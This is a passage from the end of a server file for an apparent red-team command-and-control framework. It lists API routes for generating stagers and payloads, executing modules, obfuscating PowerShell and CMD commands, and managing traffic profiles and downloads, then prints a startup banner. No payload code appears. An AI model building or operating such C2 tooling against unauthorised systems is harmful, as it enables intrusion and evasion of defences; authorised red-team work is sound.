      listStagers: 'GET /api/stagers',
      stagerFormats: 'GET /api/stagers/formats',
      generateStager: 'POST /api/stagers/generate',
      stagerDetails: 'GET /api/stagers/:id',
      deleteStager: 'DELETE /api/stagers/:id',
      
      // Payload generation
      payloadFormats: 'GET /api/payload/formats',
      generatePayload: 'POST /api/payload/generate',
      
      // Modules
      listModules: 'GET /api/modules',
      moduleDetails: 'GET /api/modules/:name',
      executeModule: 'POST /api/modules/:name/execute',
      
      // Obfuscation
      obfuscatePS: 'POST /api/obfuscate/powershell',
      obfuscateCMD: 'POST /api/obfuscate/cmd',
      obfuscateBase64: 'POST /api/obfuscate/base64',
      obfuscateXOR: 'POST /api/obfuscate/xor',
      obfuscateCustom: 'POST /api/obfuscate/custom',
      obfuscateTechniques: 'GET /api/obfuscate/techniques',
      
      // Traffic Profiles
      listProfiles: 'GET /api/profiles',
      profileDetails: 'GET /api/profiles/:name',
      
      // Downloads
      listDownloads: 'GET /api/downloads',
      downloadDetails: 'GET /api/downloads/:id',
      
      // Utilities
      encrypt: 'POST /api/utils/encrypt',
      decrypt: 'POST /api/utils/decrypt',
      hash: 'POST /api/utils/hash'
    },
    demo_mode: DEMO_MODE.enabled,
    uptime: `${Math.round((Date.now() - serverStartTime.getTime()) / 1000)}s`
  });
});

// ============================================================================
// START SERVER
// ============================================================================

console.log(`
╔══════════════════════════════════════════════════════════════════╗
║                                                                  ║
║   ████████╗██████╗  █████╗ ███╗   ██╗ ██████╗ ███████╗██████╗   ║
║   ╚══██╔══╝██╔══██╗██╔══██╗████╗  ██║██╔═══██╗██╔════╝██╔══██╗  ║
║      ██║   ██████╔╝███████║██╔██╗ ██║██║   ██║███████╗██████╔╝  ║
║      ██║   ██╔══██╗██╔══██║██║╚██╗██║██║   ██║╚════██║██╔═══╝   ║
║      ██║   ██║  ██║██║  ██║██║ ╚████║╚██████╔╝███████║██║       ║
║      ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚═╝       ║
║                                                                  ║
║                     F R A M E W O R K   L I T E                   ║
║                                                                  ║
║   Red Team Command & Control Framework                           ║
║   Version: ${VERSION.padEnd(47)}║
║   Port: ${String(PORT).padEnd(52)}║
║   Demo Mode: ${String(DEMO_MODE.enabled).padEnd(46)}║
║                                                                  ║
╚══════════════════════════════════════════════════════════════════╝
`);

// Initialize demo mode
initializeDemoMode();

// Start the server
serve({ fetch: app.fetch, port: PORT }, (info) => {
  console.log(`\n[*] ${FRAMEWORK_NAME} v${VERSION} started successfully!`);
  console.log(`[*] Server running on http://localhost:${PORT}`);
  console.log(`[*] API Documentation: http://localhost:${PORT}/`);
  console.log(`[*] Health Check: http://localhost:${PORT}/api/health`);
  console.log(`[*] Dashboard: http://localhost:${PORT}/api/dashboard`);
  console.log(`\n[!] Authorized red team use only!\n`);
});

export default app;
